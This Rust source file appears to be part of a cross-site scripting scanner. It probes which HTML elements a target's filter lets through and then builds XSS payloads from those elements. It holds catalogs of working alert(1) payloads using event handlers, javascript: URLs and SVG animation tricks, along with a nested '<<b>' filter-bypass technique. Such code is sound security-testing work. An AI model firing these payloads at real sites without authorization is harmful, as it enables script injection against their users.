//! Which elements a filter lets through, for one that leaves nothing of a value
//! with any other element in it.
//!
//! The catalog holds few payloads for a rare element, and a filter with a list
//! of allowed ones refuses the rest one by one. So once the first payloads are
//! gone without a trace, the elements are asked for by name, and the payloads are
//! made of those that came back.

use super::*;
use crate::parameter_analysis::{InjectionContext, Sealed, WayOut, WaysOut};
use crate::scanning::markers::{close_marker, open_marker};

/// Payloads without a trace before the elements are asked for. By then most
/// parameters that can be exploited are.
pub(super) const PAYLOADS_BEFORE_ASKING: usize = 15;

/// An unknown element stands for all of them.
const ANY: &str = "xss";

/// The elements with a use below. SVG names are only of use with `svg`.
const TAGS: &[&str] = &[
    ANY,
    "svg",
    "animate",
    "set",
    "animatetransform",
    "animatemotion",
    "image",
    "text",
    "a",
    "b",
    "p",
    "div",
    "img",
    "body",
    "script",
    "style",
    "iframe",
    "object",
    "embed",
    "video",
    "audio",
    "input",
    "button",
    "form",
    "select",
    "textarea",
    "details",
];

/// Handlers that need no more than the element, which `{T}` stands for. The
/// first two fire on their own. By its class one is found again that comes back
/// written another way.
const ON_ANY: &[&str] = &[
    "<{T} oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto class={CLASS}>",
    "<{T} onfocus=alert(1) autofocus tabindex=1 class={CLASS}>",
    "<{T} onmouseover=alert(1) class={CLASS}>x",
    "<{T} onpointerenter=alert(1) class={CLASS}>x",
    "<{T} onpointermove=alert(1) class={CLASS}>x",
    "<{T} onpointerrawupdate=alert(1) class={CLASS}>x",
    "<{T} onclick=alert(1) class={CLASS}>x",
    "<{T} onpointerdown=alert(1) class={CLASS}>x",
    "<{T} ontouchstart=alert(1) class={CLASS}>x",
    "<{T} ondblclick=alert(1) class={CLASS}>x",
    "<{T} onauxclick=alert(1) class={CLASS}>x",
    "<{T} onwheel=alert(1) class={CLASS}>x",
    "<{T} onscrollend=alert(1) style=display:block;overflow:auto;height:9px class={CLASS}>x<br><br>x",
    "<{T} onkeydown=alert(1) contenteditable class={CLASS}>x",
    "<{T} onbeforeinput=alert(1) contenteditable class={CLASS}>x",
    "<{T} oncopy=alert(1) class={CLASS}>x",
    "<{T} onpaste=alert(1) contenteditable class={CLASS}>x",
];

/// Payloads, and the elements each one needs. Chrome runs all of them. A URL is
/// verified by the marker of its element.
const WITH_TAGS: &[(&[&str], &str)] = &[
    (&["script"], "<script>alert(1)</script>"),
    (&["svg"], "<svg onload=alert(1)>"),
    (&["img"], "<img src=x onerror=alert(1)>"),
    (&["body"], "<body onpageshow=alert(1)>"),
    (&["body"], "<body onload=alert(1)>"),
    (
        &["svg", "animate"],
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    ),
    (
        &["svg", "set"],
        "<svg><set onbegin=alert(1) attributeName=x>",
    ),
    (
        &["svg", "animatetransform"],
        "<svg><animatetransform onbegin=alert(1) attributeName=transform>",
    ),
    (
        &["svg", "animatemotion"],
        "<svg><animatemotion onbegin=alert(1)>",
    ),
    (&["svg", "image"], "<svg><image href=x onerror=alert(1)>"),
    (&["video"], "<video src=x onerror=alert(1)>"),
    (&["audio"], "<audio src=x onerror=alert(1)>"),
    (&["style"], "<style onload=alert(1)></style>"),
    (&["object"], "<object data=x onerror=alert(1)>"),
    (&["embed"], "<embed src=/ onload=alert(1) class={CLASS}>"),
    (&["input"], "<input type=image src=x onerror=alert(1)>"),
    (&["iframe"], "<iframe onload=alert(1)>"),
    (
        &["iframe"],
        "<iframe src=javascript:alert(1) class={CLASS}>",
    ),
    (&["details"], "<details open ontoggle=alert(1)>"),
    (&["marquee"], "<marquee onstart=alert(1)>"),
    (&["a"], "<a href=javascript:alert(1) class={CLASS}>x</a>"),
    (
        &["form", "button"],
        "<form><button formaction=javascript:alert(1) class={CLASS}>x",
    ),
    (
        &["form", "input"],
        "<form action=javascript:alert(1) class={CLASS}><input type=submit>",
    ),
    (
        &["svg", "a", "animate", "text"],
        "<svg><a><animate attributeName=href values=javascript:alert(1) class={CLASS} /><text x=20 y=20>x</text></a>",
    ),
    (
        &["svg", "a", "set", "text"],
        "<svg><a><set attributeName=href to=javascript:alert(1) class={CLASS} /><text x=20 y=20>x</text></a>",
    ),
    (&["body"], "<body onresize=alert(1)>"),
    (&["body"], "<body onhashchange=alert(1)>"),
];

/// A filter that removes tags in one go leaves the `<` in front of this one, and does not
/// look again at what follows then.
pub(super) const NESTED: &str = "<<b>";

/// Payloads for such a filter, which `<` stands for [`NESTED`] in, besides [`ON_ANY`].
const WHEN_NESTED: &[&str] = &[
    "<svg onload=alert(1) class={CLASS}>",
    "<img src=x onerror=alert(1) class={CLASS}>",
    "<script class={CLASS}>alert(1)</script>",
];

/// An element that a filter lets through, to make payloads with.
pub(super) struct Allowed {
    /// Its name, and what has to come before it.
    pub(super) tag: &'static str,
    pub(super) closer: String,
    /// It comes through only behind [`NESTED`].
    pub(super) is_nested: bool,
}

impl Allowed {
    /// How `markup`, which has the element in it, is sent.
    pub(super) fn send(&self, markup: &str) -> String {
        match self.is_nested {
            true => markup.replace('<', NESTED),
            false => markup.to_string(),
        }
    }
}

/// What a filter answered about the elements in [`TAGS`].
#[derive(Default)]
pub(super) struct TagAnswer {
    /// Payloads made of those that it lets through.
    pub(super) payloads: Vec<Payload>,
    /// It lets all of them through, so it is after something else.
    pub(super) all_pass: bool,
    /// None of them came through, nor did what leads to where one would run.
    pub(super) sealed: Option<Sealed>,
    /// The value with all of them lost its end.
    pub(super) is_cut: bool,
    /// One that it lets through.
    pub(super) allowed: Option<Allowed>,
}

/// What has to come before an element for it to run where the value of `param` is.
pub(super) fn closer(param: &Param) -> String {
    let blocked = |_| false;
    let end = crate::payload::synthesis::context_closer(param.injection_context.as_ref(), blocked);
    let inert = param.inert_closer.as_deref().unwrap_or_default();
    format!("{}{inert}", end.unwrap_or_default())
}

/// `tag` as it is asked for: a start tag that its surroundings can be told by.
pub(super) fn question(tag: &str) -> String {
    format!("{}<{tag}>{}", open_marker(), close_marker())
}

/// The names of the elements that `page` left as they were in `value`, which has a
/// [`question`] for each.
pub(super) fn passing_in(page: &str, value: &str) -> Vec<String> {
    let names = value.split(open_marker()).filter_map(|part| {
        let name = part.strip_prefix('<')?.split_once('>')?.0;
        name.chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-')
            .then_some(name)
    });
    let names = names.filter(|name| page.contains(&question(name)));
    names.map(str::to_string).collect()
}

/// `value` without its [`question`]s for `names`, whatever follows the name in the tag.
pub(super) fn without_questions(value: &str, names: &[String]) -> String {
    let is_for = |part: &str| {
        let tag = part.trim_start_matches('<').trim_start_matches('/');
        names.iter().any(|name| {
            let rest = tag.strip_prefix(name.as_str());
            part.starts_with('<')
                && rest.is_some_and(|rest| !rest.starts_with(|c: char| c.is_ascii_alphanumeric()))
        })
    };
    let mut parts = value.split(open_marker());
    let lead = parts.next().unwrap_or_default().to_string();
    let kept = parts.filter(|part| !is_for(part));
    kept.fold(lead, |value, part| value + open_marker() + part)
}

/// Elements for a text, which take any handler.
const PLAIN: &[&str] = &[
    "span", "em", "strong", "i", "u", "table", "marquee", "mark", "small", "h1", "li", "math",
];

/// The elements that a filter is asked for.
pub(super) fn names() -> impl Iterator<Item = &'static str> {
    TAGS.iter().copied().chain(PLAIN.iter().copied())
}

/// The element of `allowed` to try handlers on: one that opens on its own, if there is.
fn for_handlers(allowed: &[&str]) -> Option<&'static str> {
    ["details", ANY, "b", "p", "div", "a", "button", "select"]
        .into_iter()
        .chain(["svg", "img", "iframe", "body", "video", "audio", "input"])
        .chain(PLAIN.iter().copied())
        .chain(["object"])
        .find(|tag| allowed.contains(tag))
}

/// The payloads that need none but the elements in `allowed`.
fn payloads_from(allowed: &[&str]) -> Vec<String> {
    let has = |tag: &&str| allowed.contains(tag);
    let mut out: Vec<String> = WITH_TAGS
        .iter()
        .filter(|(needs, _)| needs.iter().all(&has))
        .map(|(_, payload)| crate::scanning::markers::fill_markers(payload))
        .collect();
    // Which one hardly matters: a filter looks at handler names on their own.
    let tag = [ANY, "b", "p", "div", "a", "button", "img", "svg", "input"]
        .into_iter()
        .chain(["select", "textarea", "details", "video", "form", "body"])
        .chain(PLAIN.iter().copied())
        .chain(["object"])
        .find(has);
    if let Some(tag) = tag {
        let on_tag =
            |payload: &&str| crate::scanning::markers::fill_markers(&payload.replace("{T}", tag));
        out.extend(ON_ANY.iter().map(on_tag));
    }
    out
}

/// Whether the page of the bulk probe left a quote that leads out as it was. Another page
/// may have answered the questions for the elements.
fn quote_got_out(param: &Param, ways: WaysOut) -> bool {
    let ends = [
        (WayOut::DoubleQuote, '"'),
        (WayOut::StringDoubleQuote, '"'),
        (WayOut::SingleQuote, '\''),
        (WayOut::StringSingleQuote, '\''),
    ];
    let allowed = param.filter.as_ref().map(|filter| &filter.allowed);
    let is_out = |(way, quote)| ways.needs(way) && allowed.is_some_and(|all| all.contains(&quote));
    ends.into_iter().any(is_out)
}

impl ScanWorkerCtx {
    /// Whether `param` may have a filter to ask.
    pub(super) fn may_filter_tags(&self, param: &Param) -> bool {
        let blocked = |c: char| {
            let invalid = param.invalid_specials.as_ref();
            invalid.is_some_and(|i| i.contains(&c))
        };
        !self.args.sxss
            && !self.args.only_custom_payload
            && matches!(
                param.injection_context,
                None | Some(InjectionContext::Html(_) | InjectionContext::Css(_))
            )
            && !blocked('<')
            && !blocked('>')
    }

    /// `payloads` behind `closer`, with the call that the operator wants.
    fn behind(&self, closer: &str, payloads: Vec<String>) -> Vec<Payload> {
        let payloads =
            crate::scanning::xss_common::apply_custom_alert_substitution(payloads, &self.args);
        let payloads = payloads.into_iter();
        payloads
            .map(|p| Payload::new(format!("{closer}{p}")))
            .collect()
    }

    /// The page that `value` gets, empty if there is none.
    pub(super) async fn page_for(
        &self,
        param: &Param,
        value: String,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> String {
        let (_, body, ..) = self
            .fetch_reflection(param, &value, waf_streak, false)
            .await;
        body.map_or_else(String::new, |body| body.text)
    }

    /// Ask the filter of `param` which elements it lets through. Costs one request, and
    /// one for each element if the filter refuses the value for the others in it, or the
    /// value is too long for the server. None if some are `known`.
    pub(super) async fn ask_for_tags(
        &self,
        param: &Param,
        known: &[String],
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> TagAnswer {
        let (open, close) = (open_marker(), close_marker());
        let closer = closer(param);
        if !known.is_empty() {
            crate::dbg_log!("param {}: takes the elements {known:?}", param.name);
            let allowed: Vec<&str> = known.iter().map(String::as_str).collect();
            let handlers_on = for_handlers(&allowed).map(|tag| Allowed {
                tag,
                closer: closer.clone(),
                is_nested: false,
            });
            return TagAnswer {
                payloads: self.behind(&closer, payloads_from(&allowed)),
                allowed: handlers_on,
                ..TagAnswer::default()
            };
        }
        let end = format!("{open}{closer}{close}");
        let mut all: String = TAGS.iter().map(|tag| question(tag)).collect();
        all.push_str(&format!("{open}{NESTED}{close}"));
        let mut asked = TAGS.len() + 1;
        if !closer.is_empty() {
            all.insert_str(0, &end);
            asked += 1;
        }
        let page = self.page_for(param, all, waf_streak).await;
        let mut allowed: Vec<&str> = TAGS.to_vec();
        allowed.retain(|tag| page.contains(&question(tag)));
        let mut ends = closer.is_empty() || page.contains(&end);
        // A server that takes fewer characters shows the first questions only.
        let is_cut = page.matches(open).count() % asked != 0;
        // Nothing left between two markers: the elements were removed, not refused.
        let removed = !is_cut && page.contains(&format!("{open}{close}"));
        let is_nested =
            removed && ends && allowed.is_empty() && page.contains(&format!("{open}<{close}"));
        let mut taken = removed.then(|| (page.matches(open).count() / asked, page));
        if is_cut || (allowed.is_empty() || !ends) && !removed {
            allowed.clear();
            let mut questions: Vec<String> = TAGS.iter().map(|tag| question(tag)).collect();
            if !closer.is_empty() {
                questions.push(end);
            }
            for (chunk, asked) in questions.chunks(self.request_concurrency()).enumerate() {
                if self.cancelled() {
                    break;
                }
                let pages = asked
                    .iter()
                    .map(|question| self.page_for(param, question.clone(), waf_streak));
                let pages = futures::future::join_all(pages).await;
                for (at, page) in pages.into_iter().enumerate() {
                    let passes = page.contains(&asked[at]);
                    match TAGS.get(chunk * self.request_concurrency() + at) {
                        Some(tag) if passes => allowed.push(tag),
                        None => ends = passes,
                        Some(_) => {}
                    }
                    let copies = page.matches(open).count();
                    if !passes && copies > 0 {
                        taken = Some((copies, page));
                    }
                }
            }
        }
        if allowed.is_empty() && taken.is_none() && !self.cancelled() {
            // A filter that drops the whole value leaves no copy to read the page by.
            let page = self
                .page_for(param, format!("{open}{close}"), waf_streak)
                .await;
            taken = Some((page.matches(open).count(), page));
        }
        crate::dbg_log!(
            "param {}: allowed elements {:?}{}",
            param.name,
            allowed,
            if ends {
                ""
            } else {
                ", but not the way to them"
            }
        );
        // Elements that came back behind an end tag that did not say nothing of another copy,
        // which something else may end.
        let none_passes = allowed.is_empty();
        if !ends {
            allowed.clear();
        }
        let all_pass = allowed.len() == TAGS.len();
        let handlers_on = if is_nested {
            Some("b")
        } else {
            for_handlers(&allowed)
        };
        let handlers_on = handlers_on.map(|tag| Allowed {
            tag,
            closer: closer.clone(),
            is_nested,
        });
        let mut payloads = payloads_from(&allowed);
        if let Some(allowed) = handlers_on.as_ref().filter(|_| is_nested) {
            let on_b = ON_ANY.iter().map(|payload| payload.replace("{T}", "b"));
            let all = WHEN_NESTED
                .iter()
                .map(|payload| payload.to_string())
                .chain(on_b);
            let marked = all.map(|payload| crate::scanning::markers::fill_markers(&payload));
            payloads.extend(marked.map(|payload| allowed.send(&payload)));
        }
        if all_pass {
            // Then it is after something else. If that is the handlers, these do without;
            // for anything else the catalog has more ways around.
            payloads.retain(|payload| !payload.contains(" on"));
        }
        let sealed = taken
            .filter(|(copies, _)| none_passes && !is_nested && *copies > 0)
            .zip(param.ways_out)
            .filter(|(_, ways)| !quote_got_out(param, *ways))
            .map(|((copies, page), ways)| Sealed::without_elements(&page, copies, ways));
        TagAnswer {
            payloads: self.behind(&closer, payloads),
            all_pass,
            sealed,
            is_cut,
            allowed: handlers_on,
        }
    }
}
